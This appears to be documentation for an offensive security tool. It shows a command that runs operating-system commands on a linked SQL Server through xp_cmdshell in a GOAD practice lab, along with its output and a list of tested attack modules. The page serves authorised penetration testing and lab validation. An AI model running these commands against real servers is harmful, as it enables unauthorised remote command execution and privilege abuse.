# MSSQL Operations

> **Status — Live-validated:** Real SQL Server instances and a linked-server path were exercised on GOAD.
**Command**

```bash
killshot mssql 192.168.56.22 -u administrator -p '[REDACTED]' -d north.sevenkingdoms.local -M link_xpcmd -o ACTION=exec -o LINKED_SERVER=BRAAVOS -o CMD=whoami
```

**Observed result**

```text
[*] Running command on BRAAVOS: whoami
[+] Executed command via linked server
essos\sql_svc
```

Validated paths include login/link/impersonation enumeration, `mssql_priv`, `enable_cmdshell` enable/disable, `exec_on_link`, `link_enable_cmdshell` enable/disable, and `link_xpcmd`. Reversible configuration changes were disabled again after testing.
